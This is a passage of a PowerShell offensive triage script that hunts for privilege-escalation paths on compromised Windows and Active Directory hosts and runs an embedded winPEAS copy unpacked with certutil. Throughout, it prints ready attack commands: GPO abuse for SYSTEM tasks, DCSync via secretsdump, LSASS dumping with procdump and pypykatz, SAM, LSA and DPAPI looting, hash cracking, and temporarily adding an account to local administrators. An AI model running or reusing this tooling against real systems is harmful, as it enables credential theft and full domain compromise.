              $lk2 = @(Ldap "(gPLink=*$(P $x 'name')*)" | ForEach-Object { P $_ 'distinguishedname' })
              $fl += "$($ORD[$cl])`tWritable GPO`tyou can change the GPO $(P $x 'displayname') $(P $x 'name') ($($rs -join ', ') through $thr), linked to: $(if ($lk2.Count) { (Cap $lk2 4) -join ' ; ' } else { 'nothing yet' }). A task in it runs as SYSTEM on every computer it applies to. From Kali: python3 ~/Tools/pyGPOAbuse/pygpoabuse.py '<domain>/<user>:<pass>' -gpo-id '$((P $x 'name') -replace '[{}]', '')' -command '<command>' -dc-ip <dc>; here: SharpGPOAbuse.exe --AddComputerTask, then gpupdate /force on the target"
              continue
            }
            $gv = AdGives $cl $rs; if (-not $gv) { continue }
            $ty = if ($gv -match 'needs both') { 'half' } elseif ($cl -eq 'domain' -and $gv -match 'DCSync') { 'DCSync right' } else { 'AD object right' }
            $fl += "$($ORD[$cl])`t$ty`tyou hold $($rs -join ', ') over the $(if ($cl -eq 'domain') { "domain $odn" } else { "$cl $on" }) (through $thr): $gv"
          }
        }
        $fl = @($fl | Sort-Object); $nfl = 0
        foreach ($fe in $fl) {
          $f = "$fe".Split("`t", 3)
          if ($f[1] -eq 'half') { Inf $f[2]; continue }
          $nfl++
          if ($nfl -gt 15) { if ($f[1] -eq 'Writable GPO') { Det "[VULN] [Writable GPO] $($f[2])" } elseif ($f[1] -eq 'DCSync right') { Det "[VULN] [DCSync right] $($f[2])" } else { Det "[VULN] [AD object right] $($f[2])" }; continue }
          if ($f[1] -eq 'Writable GPO') { Hi 'Writable GPO' $f[2] } elseif ($f[1] -eq 'DCSync right') { Hi 'DCSync right' $f[2] } else { Hi 'AD object right' $f[2] }
        }
        if ($nfl -gt 15) { Inf "$($nfl - 15) more rights over objects of the domain: in the lists file" }
        if (-not $nfl) { Det "no right of this account over another object in $($objs.Count) objects of the domain (users, groups, computers, OUs, GPOs)$(if ($script:SdCut) { ', the read stopped at its limit' })" }
        elseif ($script:SdCut) { Inf 'the read of the security descriptors stopped at its limit (6000 objects or 40 seconds): BloodHound shows the rest' }
        # accounts outside the default groups that hold both replication rights on the domain: each of them can DCSync
        if ($rootsd) {
          $rep = @{}
          foreach ($ae in @(Aces $rootsd)) { $a = "$ae".Split('|'); if ($a[3] -eq 'owner' -or $a[0] -match $HIGHSID) { continue }; foreach ($r1 in @(AdRights ([int64]$a[1]) $a[2])) { $rep[$a[0]] = "$($rep[$a[0]]) $r1" } }
          $dcs2 = @($rep.Keys | Where-Object { $rep[$_] -match 'GenericAll|AllExtendedRights' -or ($rep[$_] -match 'Get-Changes-All' -and $rep[$_] -match 'Get-Changes( |$)') } | Where-Object { -not $mys.ContainsKey($_) } | ForEach-Object { SidName $_ })
          if ($dcs2.Count) { Mid "DCSync right outside the default groups: $($dcs2 -join ', '). With the password or hash of one of them: impacket-secretsdump -just-dc '<domain>/<user>:<pass>@<dc>' gives every hash of the domain" }
        }
        Det 'the rights above are the ones of this account and its groups. The rights of other accounts and the paths over several steps: SharpHound.exe or bloodhound-python'
      }
    }
  }
  # SYSVOL: Group Policy Preferences passwords and logon scripts. Every domain account can read them
  $sv = "\\$script:Domain\SYSVOL\$script:Domain"
  if (-not $localacct -and (Test-Path $sv)) {
    foreach ($f in @(& cmd.exe /c "dir /s /b `"$sv\Policies\*.xml`" 2>nul")) {
      $ls = @(Sel $f 'cpassword="[^"]+"' | Select-Object -First 3)
      if ($ls.Count) { Hi 'GPP cpassword' "Group Policy Preferences password in $f (gpp-decrypt <cpassword>):"; Ind ($ls | ForEach-Object { Cut $_.Line.Trim() 300 }) }
    }
    $scr = @(& cmd.exe /c "dir /s /b /a:-d `"$sv\scripts`" 2>nul")
    if ($scr.Count) {
      Mid "$($scr.Count) files in the logon script share $sv\scripts:"; Ind (Cap $scr 15)
      if (-not $AdminFull) { foreach ($f in @($scr | Select-Object -First 40)) { $w = AclWrite $f; if ($w) { Hi 'Writable logon script' "you can change the logon script $f ($w): it runs as every user whose account names it" } } }
      foreach ($f in @($scr | Where-Object { $_ -match '(?i)\.(bat|cmd|ps1|vbs|kix|txt|ini|xml)$' } | Select-Object -First 40)) {
        $ls = @(Sel $f '(?i)pass|pwd|/user:|cred' | Select-Object -First 4)
        if ($ls.Count) { Ind ($ls | ForEach-Object { "${f}:$($_.LineNumber): $(Cut $_.Line.Trim() 170)" }) }
      }
    }
  }
}

Sec "14. Everything outside a fresh Windows install, from $Root"
# the screen gets the names only: the folders with their files are in the lists file
$ud = @(); foreach ($l in @($BaseOut)) { if ("$l" -match '^\[DIR \] (.+?)   \(modified \S+, files (\d+)') { $ud += "$($matches[1]) ($($matches[2]) files)" } elseif ("$l" -match '^\[NOACCESS\] (.+)$' -and $matches[1] -notmatch '(?i)\\Users\\') { $ud += "$($matches[1]) (no access)" } }
if ($ud.Count) { Inf "folders Windows does not ship: $((Cap $ud 25) -join ', ')" }
# a folder of that kind that this account cannot open: deploy scripts and configs with the next credential sit in such folders
$un = @($ud | Where-Object { $_ -like '* (no access)' } | ForEach-Object { $_ -replace ' \(no access\)$', '' })
if ($un.Count -and -not $AdminFull) { Inf "closed to this account: $((Cap $un 12) -join ', '). Read them first once you are admin or SYSTEM (dir /a /s <folder>)" }
$uf = @(); foreach ($l in @($BaseOut)) { if ("$l" -match '^\[FILE\] .*?  ([A-Za-z]:\\.+)$') { $p = $matches[1]; if ($p -notmatch $SELFX) { $uf += $p } } }
if ($uf.Count) { Inf "files in default folders that Windows does not ship: $((Cap $uf 12) -join ', ')" }
D "     [DIR ] a folder Windows does not ship, with its newest interesting files.  [FILE] a file in a default folder.  [LINK] a junction."
D $BaseOut
foreach ($p in $Path) { if (Test-Path -LiteralPath $p) { D "[ROOT] $p   (another drive or an added folder, searched in sections 9 and 10)" } }
Det "-- $WIN\Temp without the log noise:"
D @(Get-ChildItem -LiteralPath "$WIN\Temp" -Force | Where-Object { -not $_.PSIsContainer -and $HotRx.IsMatch($_.Name) -and $_.Extension -ne '.log' } | Sort-Object LastWriteTime -Descending | Select-Object -First 30 | ForEach-Object { '    ' + (Line $_) })
function MsSigned($f) { $s = Get-AuthenticodeSignature -FilePath $f.FullName; "$($s.Status)" -eq 'Valid' -and "$($s.SignerCertificate.Subject)" -match 'CN=Microsoft (Windows|Corporation)' }
$msown = 'slmgr.vbs', 'winrm.vbs', 'winrm.cmd', 'gatherNetworkInfo.vbs', 'SyncAppvPublishingServer.vbs', 'pubprn.vbs', 'pagefileconfig.vbs', 'usrlogon.cmd', 'curl.exe'
# a program with a company name that is not Microsoft is a finding. Without a name (this logon cannot read it) it is a detail
$odd = @(); $anon = @()
foreach ($d in $WIN, "$WIN\System32", "$WIN\SysWOW64") {
  Get-ChildItem -LiteralPath $d -Force | Where-Object { -not $_.PSIsContainer -and $_.Extension -match '^\.(exe|bat|cmd|ps1|vbs)$' } |
    Where-Object { "$($_.VersionInfo.CompanyName)" -notmatch 'Microsoft' -and $msown -notcontains $_.Name -and $_.Name -notmatch '^(prn|iis|event)\w*\.vbs$' -and -not (MsSigned $_) } |
    ForEach-Object { $t = '{0}   [{1}]' -f (Line $_), $_.VersionInfo.CompanyName; if ("$($_.VersionInfo.CompanyName)".Trim()) { $odd += $t } else { $anon += $t } }
}
if ($odd.Count) { Mid "programs and scripts in the Windows folders that Microsoft did not ship ($($odd.Count)):"; Ind (Cap $odd 12) }
if ($anon.Count) { Det '-- programs and scripts in the Windows folders without a company name:'; D @($anon | ForEach-Object { "    $_" }) }
if ($script:IsDC) {
  $sv = @(Get-ChildItem -Path "$WIN\SYSVOL\sysvol\*\scripts\*", "$WIN\SYSVOL\sysvol\*\Policies\*\*\Preferences\*\*.xml" -Force | Where-Object { -not $_.PSIsContainer } | ForEach-Object { Line $_ })
  if ($sv.Count) { Mid "logon scripts and Group Policy Preferences files in SYSVOL ($($sv.Count)): read them for passwords"; Ind (Cap $sv 12) }
}

if ($Watch -gt 0) {
  Sec "15. Watch: programs that start and files that change ($Watch seconds)"
  Det 'a job that another account runs on a timer shows here, also when its task is hidden from you'
  $base = @{}; foreach ($p in @(Get-Process)) { $base["$($p.Id)"] = 1 }
  $tree = @{ "$PID" = 1 }; if ($script:PeasPid) { $tree["$script:PeasPid"] = 1 }
  # winPEAS started before the watch: its powershell is already running, so its children have a parent that the loop never sees start. Every process below this run joins the tree now
  $all = @(Wmi Win32_Process | Select-Object ProcessId, ParentProcessId)
  # without WMI a new program shows by name only: no parent (so the children of this run are left out by name), no account, no command line
  $wmiw = ($script:WmiOk -ne $false)
  if (-not $wmiw) { NotRead 'the account and command line of the programs that start during the watch' 'the watch lists them by name only' }
  do { $grew = $false; foreach ($q in $all) { if ($tree.ContainsKey("$($q.ParentProcessId)") -and -not $tree.ContainsKey("$($q.ProcessId)")) { $tree["$($q.ProcessId)"] = 1; $grew = $true } } } while ($grew)
  $PEASKID = '(?i)^(cmd|powershell|conhost|net1?|reg|wmic|whoami|findstr|find|icacls|sc|netsh|tasklist|schtasks|ipconfig|route|arp|systeminfo|driverquery|where|cmdkey|quser|qwinsta|query|nltest|gpresult|hostname|more|sort|timeout|csc|cvtres|certutil|nslookup|klist|dsregcmd|fltmc|auditpol|secedit|setspn|vaultcmd|winPEAS\w*)$'
  $WDULL = '(?i)^(svchost|conhost|backgroundTaskHost|RuntimeBroker|Search\w+|dllhost|WmiPrvSE|taskhostw|audiodg|smartscreen|MpCmdRun|MpDefenderCoreService|sppsvc|TrustedInstaller|TiWorker|msedge\w*|MicrosoftEdge\w*|wermgr|WerFault|CompatTelRunner|MoUsoCoreWorker|usocoreworker|MusNotif\w*|WUDFHost|sdiagnhost|DeviceCensus|slui|consent|ctfmon|LockApp|\w+ExperienceHost|SystemSettings\w*|ApplicationFrameHost|SecurityHealth\w+|CompPkgSrv|OneDrive\w*|Widgets?\w*|msiexec|WMIADAP|upfc|rundll32|mscorsvw|ngen|ngentask|GoogleUpdate|identity_helper|crashpad_handler|backgroundTransferHost|AggregatorHost|UserOOBEBroker|TextInputHost|SgrmBroker|WaaSMedicAgent|taskhost|FileCoAuth|vmtoolsd|OpenConsole|WindowsTerminal|ShellHost|sihost|dwm|LogonUI|unsecapp|Microsoft\.\w+|ms-teams\w*|msteams\w*|SDXHelper|OfficeClickToRun|SystemInformer|ProcessHacker|Taskmgr)$'
  $new = @{}; $ord = @()
  $end = (Get-Date).AddSeconds($Watch)
  while ((Get-Date) -lt $end) {
    Start-Sleep -Milliseconds 500
    foreach ($p in @(Get-Process)) {
      $id = "$($p.Id)"; if ($base.ContainsKey($id)) { continue }; $base[$id] = 1
      $w = $null; if ($wmiw) { $w = Get-WmiObject Win32_Process -Filter "ProcessId=$id" }
      if ($w) {
        if ($tree.ContainsKey("$($w.ParentProcessId)")) { $tree[$id] = 1; continue }
      } elseif (($script:PeasPid -or -not $wmiw) -and $p.ProcessName -match $PEASKID) { continue }
      if (-not $wmiw) { if ($p.ProcessName -notmatch $WDULL) { $k2 = "other|$($p.ProcessName)|"; if (-not $new.ContainsKey($k2)) { $new[$k2] = 0; $ord += $k2 }; $new[$k2]++; $new["i|$k2"] = 'account not readable' }; continue }
      if ($p.ProcessName -match $WDULL) { continue }
      $who = ''; if ($w -and $Full) { try { $o = $w.GetOwner(); if ($o.User) { $who = "$($o.Domain)\$($o.User)" } } catch { } }
      $par = ''; if ($w) { $pp2 = Get-Process -Id $w.ParentProcessId -ErrorAction SilentlyContinue; $par = if ($pp2 -and $pp2.ProcessName) { $pp2.ProcessName } else { "pid $($w.ParentProcessId)" } }
      # gone: it ended before it could be read. mine: your own account (a user without admin rights reads only the command lines of their own programs)
      $kind = if (-not $w) { 'gone' } elseif ($who -and (Mine $who)) { 'mine' } elseif (-not $who -and $w.CommandLine -and -not $AdminFull) { 'mine' } elseif (-not $who -and -not $w.CommandLine -and -not (Get-Process -Id $p.Id -ErrorAction SilentlyContinue)) { 'gone' } else { 'other' }
      $cl = if ($w -and $w.CommandLine) { $w.CommandLine } elseif ($w -and $w.ExecutablePath) { $w.ExecutablePath } else { '' }
      $key = "$kind|$($p.ProcessName)|$cl"
      if (-not $new.ContainsKey($key)) { $new[$key] = 0; $ord += $key }
      $new[$key] = $new[$key] + 1
      $new["i|$key"] = "$(if ($who) { "as $who, " })$(if ($par) { "parent $par" })"
    }
  }
  if ($ord.Count -eq 0) { Det 'no new program outside the Windows background noise' }
  foreach ($k in $ord) {
    $kind, $pname, $cl = $k.Split('|', 3)
    $times = if ($new[$k] -gt 1) { "$($new[$k]) times" } else { 'once' }
    if ($kind -eq 'gone') { Det "$pname started $times and ended before its owner and command line could be read" }
    elseif ($kind -eq 'mine') { Det "your own account started $pname $times ($($new["i|$k"])): $(Cut $cl 160)" }
    else {
      Mid "$(if ($wmiw) { 'another account' } else { 'a program' }) started $pname $times ($($new["i|$k"])): $(if ($cl) { Cut $cl 200 } else { 'its command line is not readable for you' })"
      if ($cl -and -not $AdminFull) { Pin $cl "the program that $pname started" 1 }
    }
  }
  # files: robocopy lists what changed in the last day without a copy, then the dates are read
  function Recent($d, $deep) {
    $a = @('/L', '/MAXAGE:1', '/NJH', '/NJS', '/NDL', '/NC', '/NS', '/FP', '/XJ', '/R:0', '/W:0'); if ($deep) { $a += '/S' }
    @(& robocopy.exe $d "$env:TEMP\wc-none" $a 2>$null | ForEach-Object { "$_".Trim() } | Where-Object { $_ -match '^[A-Za-z]:\\' })
  }
  $ch = @(); $sw = Get-Date; $cutd = $false
  if (Get-Command robocopy.exe -ErrorAction SilentlyContinue) {
    foreach ($d in $script:ODirs) { if (((Get-Date) - $sw).TotalSeconds -gt 45) { $cutd = $true; break }; $ch += @(Recent $d $false) }
    foreach ($d in @($script:UDirs) + @("$WIN\Tasks", "$WIN\Temp")) { if (((Get-Date) - $sw).TotalSeconds -gt 45) { $cutd = $true; break }; if (Test-Path -LiteralPath $d) { $ch += @(Recent $d $true) } }
  }
  $mark = $T0.AddMinutes(-15); $rows = @()
  foreach ($f in @($ch | Sort-Object -Unique)) {
    if ($f -match $PRUNE -or $f -match '(?i)\\AppData\\(Local|LocalLow)\\|\\wincheck-[^\\]*\.txt$|\\wc-peas' -or $f.ToLower().StartsWith($OutDir.ToLower() + '\wincheck-')) { continue }
    $i = Get-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue; if (-not $i -or $i.LastWriteTime -lt $mark) { continue }
    $rows += $i
  }
  if ($rows.Count) {
    Det 'files that changed during this run, or in the 15 minutes before it:'
    foreach ($i in @($rows | Sort-Object LastWriteTime -Descending | Select-Object -First 40)) {
      # a file time after now is a clock or servicing artefact (boot files get one), not a job of this run
      $lw = $i.LastWriteTime; $now = Get-Date
      $fut = ($lw -gt $now.AddMinutes(1))
      $t = "$($lw.ToString($(if ($lw.Date -eq $now.Date) { 'HH:mm:ss' } else { 'yyyy-MM-dd HH:mm:ss' })))$(if ($fut) { ' (a time in the future: clock or file time is off, not a job)' } elseif ($lw -ge $T0) { ' (during the run)' })  $($i.FullName)  ($($i.Length) bytes)"
      # a log or state file of an installed program changes all day: a plain line. Anything else outside your own profile is a job's output
      $state = ($i.Name -match '(?i)\.(log|bxlog|etl|jsonl?|tmp|dat|lock|pid|db|\w+-wal|\w+-shm)$|log|timestamps?$' -or $i.FullName -match '(?i)\\(logs?|crashpad|cache|telemetry)\\')
      if ($state -or $fut -or $i.FullName.ToLower().StartsWith("$env:USERPROFILE\".ToLower())) { Det $t } else { Mid "file changed at $t" }
    }
    if ($rows.Count -gt 40) { Det "... $($rows.Count - 40) more" }
  } else { Det 'no file changed in the unusual folders during this run or in the 15 minutes before it' }
  if ($cutd) { Inf 'the file check stopped at its 45 second limit: not every folder was read' }
}

Sec 'Summary'
if ($AdminFull) { Inf "this shell is already $(if ($MySid -eq 'S-1-5-18') { 'SYSTEM' } else { 'admin (elevated)' }): no privesc is needed. Next: SYSTEM with PsExec64.exe -accepteula -s -i cmd, then loot SAM, LSA secrets, LSASS, DPAPI and the files of other users" }
# what an admin or SYSTEM finds on this host, each with the line that reads it. Named and not dumped: the script reads no hash, no LSA secret
# and no memory of LSASS (the saved passwords of the account it runs as are another matter: section 8 opens those)
if ($AdminFull) {
  $hold = @('the hashes of the local accounts (SAM): nxc smb <this host> -u <admin> -p <password> --sam')
  $sa = @($script:SvcAcct | Select-Object -Unique)
  $hold += "the LSA secrets$(if ($sa.Count) { ", with the password of the service accounts $((Cap $sa 6) -join ', ')" }): nxc smb <this host> -u <admin> -p <password> --lsa"
  if ($script:Domain -and -not $script:IsDC) { $hold += "the cached logons of domain users (DCC2, up to $(Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'CachedLogonsCount')): in the same --lsa output, crack with hashcat -m 2100" }
  if ("$(Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'AutoAdminLogon')" -eq '1' -and -not (Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'DefaultPassword')) { $hold += "the autologon password of $(Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'DefaultUserName') (an LSA secret, DefaultPassword): in the --lsa output" }
  if (@($script:SessA).Count) { $hold += "the credentials of the logon sessions of $((Cap $script:SessA 6) -join ', '): in LSASS (procdump64.exe -accepteula -ma lsass.exe lsass.dmp, then on Kali pypykatz lsa minidump lsass.dmp)" }
  if (@($script:TaskPw).Count) { $hold += "the stored password of the task accounts $(@($script:TaskPw | Select-Object -Unique) -join ', '): nxc smb <this host> -u <admin> -p <password> --dpapi" }
  $dk = @(Files "$U\AppData\Roaming\Microsoft\Protect\S-1-5-21-*\*" | ForEach-Object { Owner $_.FullName } | Where-Object { $_ } | Select-Object -Unique)
  if ($dk.Count) { $hold += "the DPAPI master keys of $((Cap $dk 8) -join ', ') (they open the saved credentials, vaults and browser logins of those users): nxc smb <this host> -u <admin> -p <password> --dpapi" }
  $cm = @(Files @("$U\AppData\Local\Microsoft\Credentials\*", "$U\AppData\Roaming\Microsoft\Credentials\*") | ForEach-Object { Owner $_.FullName } | Where-Object { $_ } | Select-Object -Unique)
  if ($cm.Count) { $hold += "saved credentials (Credential Manager) of $((Cap $cm 8) -join ', '): in the --dpapi output" }
  $bl = @(Files @("$U\AppData\Local\Google\Chrome\User Data\*\Login Data", "$U\AppData\Local\Microsoft\Edge\User Data\*\Login Data", "$U\AppData\Roaming\Mozilla\Firefox\Profiles\*\logins.json") | ForEach-Object { Owner $_.FullName } | Where-Object { $_ } | Select-Object -Unique)
  if ($bl.Count) { $hold += "saved browser logins of $((Cap $bl 8) -join ', '): in the --dpapi output (Chrome, Edge); firefox_decrypt.py on Kali with a copy of the profile folder (Firefox)" }
  if ($script:IsDC) { $hold += "the domain database (ntds.dit), every hash of the domain: impacket-secretsdump -just-dc '<domain>/<admin>:<password>@<this host>'" }
  if (@($script:Shadow).Count) { $hold += "$(@($script:Shadow).Count) shadow copies with older SAM, SYSTEM and SECURITY hives (section 8)" }
  Inf 'this host holds, for an admin or SYSTEM (named here, not read by the script):'; Ind $hold
}
if ($AdminFull) { Inf "loot from Kali needs a login that is admin here. A SYSTEM shell with no such password: net localgroup administrators <account you hold> /add, then nxc smb <this host> -u <account> -p <password> --sam --lsa, then net localgroup administrators <account> /delete. Sections 8 to 10 above read every profile, history and script with these rights" }
else { Inf 'after the privesc: run wincheck again as admin or SYSTEM. Sections 8 to 10 then read every profile, history and script, where the next credential often sits' }
if ($script:HI.Count) { Inf "$($script:HI.Count) lines marked [VULN], in the order found. The words in [ ] after the tag are the type: search them in your notes for the how-to:"; $n = 0; foreach ($h in $script:HI) { $n++; "  $n. $(Cut $h 230)" } }
elseif ($script:NR.Count) { Inf "no [VULN] line, but the result is not complete: $($script:NR.Count) sources were closed to this shell (below)" }
else { Inf 'no [VULN] line' }
if ($script:NR.Count) { Inf "not read in this shell, so no line above can rule these out:"; foreach ($r in $script:NR) { "       - $r" } }
# every saved password that the account of this shell may open is printed in section 8. What stayed closed needs one more step, named here
if ($script:ND.Count) { Inf "saved secrets that this run found and did not open, each with the one way that opens it:"; foreach ($r in $script:ND) { "       - $r" } }
Inf "then: the $script:NM [+] lines above$(if ($script:NK) { ', then the [k] lines (last resort)' })$(if ($script:PeasPid) { ', then the winPEAS report' })"
if ($script:Empty.Count) { Inf "nothing found in: $($script:Empty -join '; ')" }
# a host whose clock is set back during the run (time sync after a revert) gives a negative difference: say so, print no wrong number
$tts = [int]((Get-Date) - $T0).TotalSeconds
Inf "triage time: $(if ($tts -ge 0) { "$tts seconds" } else { 'not known (the clock of this host was set back during the run)' })$(if ($Log) { ".  Report: $Log" })"
if ($script:SecN) { $script:SecTimes += "$($script:SecN -replace '^(\d+)\..*$', '$1') $([int]((Get-Date) - $script:SecT).TotalSeconds)s" }
Det "seconds per section: $($script:SecTimes -join ', ')"
if ($Lists) { Inf "every long list (folders, services, ports, more password lines): $Lists" }
# the only try in the run: under a try, one refused read would end everything, so the triage above runs without one
if ($script:PeasPid) { try { PeasWait } finally { PeasStop } }
}

# ---- winPEAS: started in the background at the beginning, with no keyboard, so that nothing in it can wait for input ----
$script:PeasPid = 0; $script:PeasOut = ''; $script:PeasTmp = ''
function PeasStart {
  if ($NoPeas) { return }
  $run = $null
  $is64 = [bool]($env:PROCESSOR_ARCHITEW6432 -or $env:PROCESSOR_ARCHITECTURE -eq 'AMD64')
  $names = @('winPEASany.exe', 'winPEASx86.exe', 'winPEAS.exe', 'winPEAS.bat', 'winPEAS.ps1'); if ($is64) { $names = @('winPEASx64.exe') + $names }
  foreach ($n in $names) { $f = "$Here\$n"; if (Test-Path -LiteralPath $f) { $run = $f; break } }
  if (-not $run -and $Self) {
    # the copy inside this file: base64 lines after the marker, decoded by certutil
    $me = @(Get-Content -LiteralPath $Self); $at = -1
    for ($i = $me.Count - 1; $i -ge 0; $i--) { if ($me[$i] -eq '#PEAS-BASE64#') { $at = $i; break } }
    if ($at -ge 0) {
      $b = "$OutDir\wc-peas.b64"; $run = "$OutDir\wc-peas.ps1"
      $me[($at + 1)..($me.Count - 1)] | Where-Object { $_ -and $_ -notmatch '^#>' } | Set-Content -LiteralPath $b -Encoding ASCII
      Remove-Item -LiteralPath $run -Force -ErrorAction SilentlyContinue
      certutil.exe -f -decode $b $run 2>&1 | Out-Null
      Remove-Item -LiteralPath $b -Force -ErrorAction SilentlyContinue
      if (-not (Test-Path -LiteralPath $run)) { Inf 'winPEAS: the copy inside this file did not unpack (antivirus removes it, or certutil is blocked)'; return }
      $script:PeasTmp = $run
    }
  }
  if (-not $run) { Inf "winPEAS: none found. Put winPEASx64.exe, winPEASany.exe, winPEAS.bat or winPEAS.ps1 next to this script"; return }
  # .out, not .txt: the password search of winPEAS reads *.txt on every drive, and a .txt report here would feed it its own output without end
  $script:PeasOut = "$OutDir\wincheck-$env:COMPUTERNAME-$Stamp-winpeas.out"
  $inner = if ($run -match '(?i)\.ps1$') { "powershell.exe -NoProfile -ExecutionPolicy Bypass -File `"$run`"" } elseif ($run -match '(?i)\.exe$') { "`"$run`" notcolor" } else { "`"$run`"" }
  $p = Start-Process -FilePath $env:ComSpec -ArgumentList "/c `"$inner < nul > `"$script:PeasOut`" 2>&1`"" -WindowStyle Hidden -PassThru
  if ($p -and $p.Id) { $script:PeasPid = $p.Id; Inf "winPEAS runs in the background ($($run -replace '^.*\\', ''), pid $($p.Id)): its report goes to $script:PeasOut  (to stop it by hand: taskkill /PID $($p.Id) /T /F)" }
  else { Inf 'winPEAS did not start from this shell' }
}
function PeasAlive { $script:PeasPid -and (Get-Process -Id $script:PeasPid -ErrorAction SilentlyContinue) }
function PeasStop {
  if (PeasAlive) { taskkill.exe /PID $script:PeasPid /T /F 2>&1 | Out-Null }
  if ($script:PeasTmp) { Remove-Item -LiteralPath $script:PeasTmp -Force -ErrorAction SilentlyContinue }
  $script:PeasPid = 0
}
function PeasSize { $i = Get-Item -LiteralPath $script:PeasOut -ErrorAction SilentlyContinue; if ($i) { $i.Length } else { 0 } }
# the section winPEAS is in: the last heading line of its report
function PeasAt {
  $l = @(Get-Content -LiteralPath $script:PeasOut -ErrorAction SilentlyContinue); $lo = [Math]::Max(0, $l.Count - 400)
  for ($i = $l.Count - 1; $i -ge $lo; $i--) {
    if ($l[$i] -match '=+\|\|\s*([^|=]{3,70})') { return $matches[1].Trim() }
    if ($l[$i] -match '[^\x00-\x7F]{6,}\S?\s+([A-Za-z][\x20-\x7E]{3,60}?)\s+\S?[^\x00-\x7F]{6,}') { return $matches[1].Trim() }
  }
  ''
}
# the end of the winPEAS report, read while winPEAS still writes it
function PeasTail {
  $s = $null; try { $s = [IO.File]::Open($script:PeasOut, 'Open', 'Read', 'ReadWrite, Delete') } catch { return '' }
  try { $n = [int][Math]::Min(65536, $s.Length); [void]$s.Seek(-$n, 'End'); $b = New-Object byte[] $n; [void]$s.Read($b, 0, $n); [Text.Encoding]::ASCII.GetString($b) } finally { $s.Close() }
}
# the last part of winPEAS.ps1 greps every config, text and log file of every drive: thousands of log lines, and on PowerShell 4 it walks the
# Application Data junctions again and again. wincheck section 10 already read the password lines of scripts and configs, so this part gets a time limit
$PEASSCAN = 'Password Check in Files|Looking through each drive|Possible Password found'
function PeasWait {
  $limit = 300; if ($env:WCQ -match '^\d+$') { $limit = [int]$env:WCQ }
  $slimit = 120; if ($env:WCS -match '^\d+$') { $slimit = [int]$env:WCS }
  $scan = -1
  Sec 'winPEAS'
  if (-not (PeasAlive)) { Inf "winPEAS has finished: $script:PeasOut ($([int]((PeasSize) / 1KB)) KB)"; if ((PeasSize) -lt 2000) { Mid 'the winPEAS report is almost empty: antivirus or AppLocker stopped it. Read the file for the reason' }; return }
  Inf "the triage above is complete. winPEAS still runs: Ctrl+C stops it here, the report keeps what is written. It stops by itself after $limit seconds without output"
  $last = PeasSize; $quiet = 0; $tick = 0
  while (PeasAlive) {
    Start-Sleep -Seconds 5; $tick += 5
    $sz = PeasSize
    if ($sz -ne $last) { $last = $sz; $quiet = 0 } else { $quiet += 5 }
    if ($quiet -ge $limit) { $a = ''; if ($Full) { $a = PeasAt }; PeasStop; Mid "winPEAS wrote nothing for $limit seconds and was stopped$(if ($a) { " (it was at: $a)" }). Its report up to that point: $script:PeasOut"; return }
    if ($scan -lt 0 -and $tick % 15 -eq 0 -and (PeasTail) -match $PEASSCAN) { $scan = $tick }
    if ($scan -ge 0 -and $tick - $scan -ge $slimit) { PeasStop; Inf "winPEAS was stopped $slimit seconds into its password search through all files (mostly log lines that look like a password; section 10 above read the password lines of scripts and configs). Every check before it is complete in: $script:PeasOut ($([int]((PeasSize) / 1KB)) KB)"; return }
    if ($tick % 60 -eq 0) { Inf "  winPEAS: $([int]($tick / 60)) min, $([int]($sz / 1KB)) KB written$(if ($quiet -ge 60) { ", quiet for $quiet s" })$(if ($Full) { $a = PeasAt; if ($a) { ", at: $a" } })" }
  }
  Inf "winPEAS has finished: $script:PeasOut ($([int]((PeasSize) / 1KB)) KB)"
  if ((PeasSize) -lt 2000) { Mid 'the winPEAS report is almost empty: antivirus or AppLocker stopped it. Read the file for the reason' }
}

# ---- run ----
function CanPut($d) {
  if (-not $d -or -not (Test-Path -LiteralPath $d)) { return $false }
  $t = "$d\wc-$PID.tmp"; 'x' | Out-File -FilePath $t -ErrorAction SilentlyContinue
  if (Test-Path -LiteralPath $t) { Remove-Item -LiteralPath $t -Force; $true } else { $false }
}
$OutDir = ''
if ($Out) { if (-not (Test-Path -LiteralPath $Out)) { New-Item -ItemType Directory -Path $Out -Force | Out-Null }; if (CanPut $Out) { $OutDir = (Resolve-Path -LiteralPath $Out).Path } }
if (-not $OutDir) { $here2 = (Get-Location).Path; if ($here2 -match '^[A-Za-z]:\\' -and (CanPut $here2)) { $OutDir = $here2 } }
if (-not $OutDir -and (CanPut $env:TEMP)) { $OutDir = $env:TEMP }
$OutDir = $OutDir.TrimEnd('\')
# a shell without a usable TEMP folder (a logon without a profile: RunasCs, a service account, a guest operation). PowerShell then
# cannot test its own script policy there: a child script (winPEAS) stops with "defined in a different language mode", and Add-Type
# fails. For this process and its children TEMP and TMP point to the report folder; nothing is written outside it
$script:TempWas = ''
if ($OutDir) {
  $tp = "$env:TEMP"; $tok = $false
  try { $tok = ($tp -and (Test-Path -LiteralPath $tp) -and [bool](AclWrite $tp)) } catch { $tok = $false }
  if (-not $tok) { $script:TempWas = $(if ($tp) { $tp } else { '(not set)' }); $env:TEMP = $OutDir; $env:TMP = $OutDir }
}
$Stamp = Get-Date -Format 'yyyyMMdd-HHmm'
$Log = if ($OutDir) { "$OutDir\wincheck-$env:COMPUTERNAME-$Stamp.txt" } else { '' }
$Lists = if ($OutDir) { "$OutDir\wincheck-$env:COMPUTERNAME-$Stamp-lists.txt" } else { '' }
$script:Pend = ''; $script:Empty = @()
function Show($l) { $l; if ($Log) { $l | Out-File -FilePath $Log -Append -Encoding UTF8 -Width 4000 } }
# every line goes to the lists file. A line without the detail mark goes to the screen and the report too.
# A section header waits for its first line: a section with nothing to show is named in the summary instead
function Emit($l) {
  $l = "$l"; $det = ($l.Length -gt 0 -and $l[0] -eq [char]1); if ($det) { $l = $l.Substring(1) }
  if ($Lists) { $l | Out-File -FilePath $Lists -Append -Encoding UTF8 -Width 4000 }
  if ($det -or $l -eq '') { return }
  if ($l -match '^==== (.+) ====$') {
    if ($script:Pend) { $script:Empty += ($script:Pend -replace '^\d+\. ', '' -replace ' \(.*$', '' -replace '(, from |: ).*$', '') }
    $script:Pend = $matches[1]; return
  }
  if ($script:Pend) { $h = "==== $script:Pend ===="; $script:Pend = ''; Show ''; Show $h }
  Show $l
}
if (-not $Log) { $NoPeas = $true; 'no folder to write the report to: output on the screen only, winPEAS off' }
